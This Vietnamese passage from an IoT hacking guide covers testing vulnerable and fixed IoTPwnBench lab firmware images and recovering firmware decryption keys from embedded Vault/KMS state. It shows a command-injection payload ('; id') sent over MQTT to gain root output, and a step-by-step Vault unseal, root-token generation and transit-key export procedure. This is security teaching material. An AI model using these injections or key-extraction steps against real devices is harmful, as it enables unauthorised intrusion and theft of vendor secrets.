[IoTPwnBench](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench) cung cấp các ảnh Yocto `qemuarm64` tổng hợp, mỗi ảnh có một cấu hình thiết bị và một điểm yếu, cùng với các bản sao đã được khắc phục để so sánh.<sup>[[16]](#references)</sup> Đây là các ảnh dùng trong phòng thí nghiệm, **không phải firmware của nhà sản xuất**: một số trường hợp bắt nguồn từ radio truyền các khung ứng dụng qua MQTT hoặc TCP thay vì mô phỏng radio.<sup>[[17]](#references)</sup> Chỉ chạy chúng trong một môi trường cô lập, có thể hủy bỏ; không để lộ các cổng được chuyển tiếp ra các mạng không đáng tin cậy.<sup>[[16]](#references)</sup>

Để kiểm thử hồi quy một lỗ hổng khai thác, hãy tạo một image và bản song sinh `-fixed` của nó, rồi khởi động từng bản **mỗi lần một bản**, và gửi cùng một đầu vào cho mỗi bản.<sup>[[17]](#references)[[18]](#references)</sup> Bản song sinh đã sửa vẫn giữ nguyên thiết bị và dịch vụ nhưng loại bỏ điểm yếu được nhắm tới.<sup>[[18]](#references)</sup> `--only-fixed` chỉ chọn các image đã được khắc phục, và `--firmware` giới hạn quá trình tạo bản dựng ở một ID chính xác.<sup>[[19]](#references)</sup> Docker Compose tạo image Yocto; để khởi động trên máy chủ cần QEMU và `zstd`, hoặc `scripts/run-qemu-docker.sh` trên máy chủ Docker Linux.<sup>[[16]](#references)</sup>

Ví dụ, từ thư mục gốc của kho benchmark, hãy so sánh trường hợp [command-injection](../../pentesting-web/command-injection.md) trong quy trình bảo trì MQTT của ổ cắm thông minh.<sup>[[17]](#references)</sup> Khởi động image dễ bị tấn công trong một cửa sổ terminal, sau đó chạy ứng dụng khách trong một cửa sổ khác; dừng QEMU trước khi khởi động image đã sửa và gửi lại cùng một yêu cầu từ ứng dụng khách.<sup>[[17]](#references)[[18]](#references)[[19]](#references)</sup> Ứng dụng khách sử dụng cổng MQTT được chuyển tiếp tới máy chủ `1883`; phản hồi từ image dễ bị tấn công có chứa `uid=0(root)`, trong khi image đã sửa không nên thực thi `id` được chèn vào.<sup>[[17]](#references)[[18]](#references)</sup> Thao tác này kiểm tra dấu hiệu khai thác, chứ không chỉ một phát hiện tĩnh.

```bash
FIRMWARE=smartplug-cwe078-os-command-injection docker compose run --rm yocto
./scripts/build-all.sh --only-fixed --firmware smartplug-cwe078-os-command-injection-fixed
FIRMWARE=smartplug-cwe078-os-command-injection ./scripts/run-qemu.sh
# In a second terminal while the guest is running:
python3 scripts/exploit-mqtt-maintenance.py smartplug relay-schedule 'weekday-18:00; id'
# Stop the first guest, then boot the twin and repeat the client command.
FIRMWARE=smartplug-cwe078-os-command-injection-fixed ./scripts/run-qemu.sh
```

Để biết các ID image khác và ứng dụng khách kiểm thử theo từng giao thức, hãy xem hướng dẫn payload thiết bị của benchmark. Trường hợp PLC mô phỏng chuyển tiếp cổng Modbus/TCP của máy khách `502` tới máy chủ `1502`; các trang về [Modbus](../../network-services-pentesting/pentesting-modbus.md) và [MQTT](../../network-services-pentesting/1883-pentesting-mqtt-mosquitto.md) trình bày các giao thức nền tảng.<sup>[[17]](#references)</sup>

## <span class="translation-source-anchor" id="recovering-firmware-decryption-keys-from-embedded-kmsvault-state"></span>Khôi phục khóa giải mã phần sụn từ trạng thái KMS/Vault nhúng

Khi ảnh cập nhật kết hợp siêu dữ liệu văn bản thuần nhỏ với một khối dữ liệu entropy cao lớn, hãy phân tích sơ bộ vùng chứa trước khi thử vét cạn bất cứ thứ gì:<sup>[[1]](#references)</sup>

- Xuất các header, độ lệch và ranh giới dòng bằng `hexdump`, `xxd`, `strings -tx`, `base64 -d` và `binwalk -E`.
- `Salted__` thường cho biết định dạng `enc` của OpenSSL: 8 byte tiếp theo là salt và phần byte còn lại là văn bản mã hóa.
- Một trường Base64 giải mã thành đúng `256` byte là dấu hiệu rõ ràng cho thấy bạn có thể đang xem một văn bản mã hóa RSA-2048 dùng để bọc mật khẩu/khóa phiên ngẫu nhiên của firmware.
- Dữ liệu PGP tách rời trong cùng tệp thường chỉ bảo vệ tính xác thực; đừng cho rằng đó là cơ chế bảo mật tính bí mật.

Nếu việc tìm khóa tĩnh (`grep`, `strings`, tìm kiếm PEM/PGP) không có kết quả, hãy đảo ngược **quy trình giải mã khi vận hành** thay vì chỉ tìm khóa riêng:

- Giải dịch ngược tệp nhị phân của trình cập nhật / quản lý và lần theo thành phần đọc blob đã mã hóa, helper/API nào mở bọc nó, cũng như tên khóa logic được yêu cầu.
- Tìm kiếm trong hệ thống tệp gốc đã trích xuất để tìm trạng thái KMS (`vault/`, `transit/`, `pkcs11`, `keystore`, `sealed-secrets`), cùng các tệp unit và tập lệnh khởi tạo.
- Coi lệnh rõ dạng `vault operator unseal ...`, khóa khôi phục, token bootstrap hoặc tập lệnh tự động mở niêm phong KMS cục bộ là tương đương với khóa riêng.

Nếu thiết bị có sẵn tệp nhị phân Vault gốc và backend lưu trữ, thường sẽ dễ tái tạo môi trường đó hơn là triển khai lại phần nội bộ của Vault:

```bash
vault server -config=/tmp/vault.hcl
vault operator unseal <share1>
vault operator unseal <share2>
vault operator unseal <share3>

OTP=$(vault operator generate-root -generate-otp)
INIT=$(vault operator generate-root -init -otp="$OTP" 2>&1 | sed 's/\x1b\[[0-9;]*m//g')
NONCE=$(printf '%s\n' "$INIT" | awk '/Nonce/ {print $2}')
vault operator generate-root -nonce="$NONCE" "<share1>"
vault operator generate-root -nonce="$NONCE" "<share2>"
FINAL=$(vault operator generate-root -nonce="$NONCE" "<share3>" 2>&1 | sed 's/\x1b\[[0-9;]*m//g')
TOKEN=$(vault operator generate-root -decode="$(printf '%s\n' "$FINAL" | awk '/Root Token/ {print $3}')" -otp="$OTP")
```

Khi đã có quyền root trên bản sao KMS:

- Chỉ cho phép xuất khóa transit trong bản sao cô lập: `vault write transit/keys/<name>/config exportable=true`
- Xuất khóa mở bọc: `vault read transit/export/encryption-key/<name>`
- Thử khóa RSA khôi phục được với đúng cặp đệm/hash mà KMS sử dụng. Giải mã PKCS#1 v1.5 thất bại và giải mã OAEP mặc định thất bại **không** chứng minh khóa sai; nhiều luồng dựa trên Vault dùng OAEP với SHA-256, trong khi các thư viện phổ biến mặc định dùng SHA-1.
- Nếu payload bắt đầu bằng `Salted__`, hãy tái tạo chính xác KDF OpenSSL của nhà sản xuất (`EVP_BytesToKey`, thường là MD5 trên các thiết bị đời cũ) trước khi thử giải mã AES-CBC.

Như vậy, vấn đề "firmware được mã hóa" trở thành một bài toán tổng quát hơn: **khôi phục các khóa vận hành phía thiết bị, rồi tái tạo chính xác các tham số mở bọc + KDF ngoại tuyến**.

## <span class="translation-source-anchor" id="training-and-certifications"></span>Đào tạo và Chứng chỉ

- [https://www.attify-store.com/products/offensive-iot-exploitation](https://www.attify-store.com/products/offensive-iot-exploitation)

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Bẻ khóa firmware bằng Claude: Kỹ năng cấp cao, mức độ tự chủ cấp thấp](https://bishopfox.com/blog/cracking-firmware-with-claude-senior-level-skill-junior-level-autonomy)
- [2] [Phương pháp kiểm thử bảo mật firmware](https://scriptingxss.gitbook.io/firmware-security-testing-methodology/)
- [3] [Thực hành hack IoT: Cẩm nang toàn diện về tấn công Internet vạn vật](https://www.amazon.co.uk/Practical-IoT-Hacking-F-Chantzis/dp/1718500904)
- [4] [Khai thác lỗ hổng zero-day trên phần cứng bị bỏ mặc – blog Trail of Bits](https://blog.trailofbits.com/2025/07/25/exploiting-zero-days-in-abandoned-hardware/)
- [5] [Một thiết bị thông minh giá 20 đô la đã giúp tôi truy cập vào nhà bạn như thế nào](https://bishopfox.com/blog/how-a-20-smart-device-gave-me-access-to-your-home)
- [6] [Giờ bạn đã thấy tôi: Giờ bạn đã bị chiếm quyền](https://labs.taszk.io/articles/post/nowyouseemi/)
- [7] [Synacktiv - Khai thác Tesla Wall Connector qua đầu nối cổng sạc - Phần 2: vượt qua cơ chế chống hạ cấp](https://www.synacktiv.com/en/publications/exploiting-the-tesla-wall-connector-from-its-charge-port-connector-part-2-bypassing)
- [8] [Làm đèn nhấp nháy: Khai thác Philips Hue Bridge qua mạng không dây](https://www.synacktiv.com/en/publications/make-it-blink-over-the-air-exploitation-of-the-philips-hue-bridge.html)
- [9] [ROOT Tesla OS trên QEMU Phần 1: Giải nén](https://cn0xroot.wordpress.com/2026/09/19/root-tesla-os-on-qemu-part-1-unpacking)
- [10] [Tài liệu nhân Linux - dm-linear](https://docs.kernel.org/admin-guide/device-mapper/linear.html)
- [11] [ROOT Tesla OS trên QEMU Phần 2: Gỡ lỗi và sửa lỗi](https://cn0xroot.wordpress.com/2026/09/20/root_tesla_os_on_qemu_part_2_debugging_fixing)
- [12] [Mật khẩu BIOS Dell: Mã hóa XOR yếu cho phép khôi phục từ bộ nhớ flash SPI (CVE-2026-40639)](https://mdsec.co.uk/2026/07/dell-bios-passwords-weak-xor-encryption-allows-recovery-from-spi-flash-cve-2026-40639)
- [13] [R3n5k1/dellpwn - Công cụ khôi phục mật khẩu BIOS Dell](https://github.com/R3n5k1/dellpwn)
- [14] [VoidStar Security — Ôn lại kỹ thuật hack phần cứng, phần 2](https://voidstarsec.com/blog/brushing-up-part-2)
- [15] [Cách thức và lý do chúng tôi hack ví phần cứng Cypherock: Toàn bộ câu chuyện](https://www.darknavy.org/blog/how_and_why_we_hacked_cypherock_hardware_wallet_the_full_story/)
- [16] [README của IoTPwnBench](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench)
- [17] [Các kịch bản và payload thiết bị gốc của IoTPwnBench](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench/blob/main/docs/device-payloads.md)
- [18] [Hướng dẫn xây dựng firmware và các bản sao số đã hiệu chỉnh của IoTPwnBench](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench/blob/main/docs/adding-a-firmware.md)
- [19] [Tập lệnh chọn bản dựng IoTPwnBench](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench/blob/main/scripts/build-all.sh)
- [20] [Độ chế My Arcade Contra Pocket Player - Phần II](https://trustedsec.com/blog/hacking-the-my-arcade-contra-pocket-player-part-ii)

{{#include ../../banners/hacktricks-training.md}}
